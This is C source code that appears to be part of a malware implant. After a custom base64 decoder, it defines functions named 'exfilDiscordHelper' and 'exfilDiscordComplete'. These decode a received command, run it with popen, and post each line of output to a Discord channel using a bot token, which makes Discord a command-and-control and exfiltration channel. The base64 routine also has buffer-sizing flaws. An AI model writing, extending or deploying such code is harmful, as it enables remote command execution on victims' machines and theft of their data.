int lookup(const char target){
    const char *TABLE = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    // printf("Looking up %c\n", target);
    if(target == '='){
        return 0;
    }

    char *ptr = strchr(TABLE, target);
    if(ptr != NULL){
        size_t index = ptr - TABLE;
        return index;
    }
    
    return -1; // Not found
}

char * base64decode(char * input){
    size_t length = strlen(input);
    char * decoded_text = malloc(length);
    char * encoded_text;
    
    // snprintf(decoded, sizeof(decoded), "%s", input);

    
    int current = 0;
    int position_decoded_text = 0;

    // Check whether input includes equal
    if(length%4!=0){
        if(length%4==3){
            length += 2;
            encoded_text = malloc(length);
            snprintf(encoded_text, length, "%s%s", input, "=");
        }else if(length%4==2){
            length += 3;
            encoded_text = malloc(length);
            snprintf(encoded_text, length, "%s%s", input, "==");
        }
    }else{
        length += 1;
        encoded_text = malloc(length);
        snprintf(encoded_text, length, "%s", input);
    }
    // printf("%s %c\n", encoded_text, encoded_text[current+3]);
    while((current+3)< length){
        uint32_t chunk = 
            ((uint32_t)(unsigned char) lookup(encoded_text[current])<< 18) |   
            ((uint32_t)(unsigned char) lookup(encoded_text[current+1])<< 12) | 
            ((uint32_t)(unsigned char) lookup(encoded_text[current+2])<< 6) | 
            ((uint32_t)(unsigned char) lookup(encoded_text[current+3]));
        // basically chunk now contains 24 bits (4*6 bits)
 
        // printf("%032b\n", chunk); 
        decoded_text[position_decoded_text++] = (char) (chunk>>16 & 0b11111111); // Shift chunk to the right and get the left most 6 bits
        decoded_text[position_decoded_text++] = (char) (chunk>>8 & 0b11111111);
        decoded_text[position_decoded_text++] = (char) (chunk & 0b11111111);

        current+=4; // go to the next 4 bytes    
    }

    decoded_text[position_decoded_text] = '\0';
    free(encoded_text);
    return decoded_text;
}

void exfilDiscordHelper(char *resetToken, char *channelId, char *message){
    char *hostname = "discord.com";
    char *portNumber = "443";
    char headers[21+strlen(resetToken)+1];
    snprintf(headers, sizeof(headers), "Authorization: Bot %s\r\n", resetToken);
    char path[26+strlen(channelId)+1];
    snprintf(path, sizeof(path), "api/v10/channels/%s/messages", channelId);
    char *encoded_text= url_encode(message);
    char parameter[8+strlen(encoded_text)+1];
    snprintf(parameter, sizeof(parameter), "content=%s", encoded_text);

    POST_HTTPS_EXTRA_HEADER_SILENT(hostname, portNumber, path, headers, parameter);
}

void exfilDiscordComplete(char *command, char *resetToken, char *channelId){
    FILE *fp;
    char buffer[30000] = {0};  
    char *base64decoded_command = base64decode(command);
    fp = popen(base64decoded_command, "r");

    if (fp == NULL) {
        perror("popen failed");
        exit(EXIT_FAILURE);
    }
    free(base64decoded_command);


    // Case if the command output is too large
    while(fgets(buffer, sizeof(buffer), fp) != NULL) {
        // Remove newline character if present
        size_t len = strlen(buffer);
        if (len > 0 && buffer[len - 1] == '\n') {
            buffer[len - 1] = '\0';
        }
        exfilDiscordHelper(resetToken, channelId, buffer);
    }

    fclose(fp);
}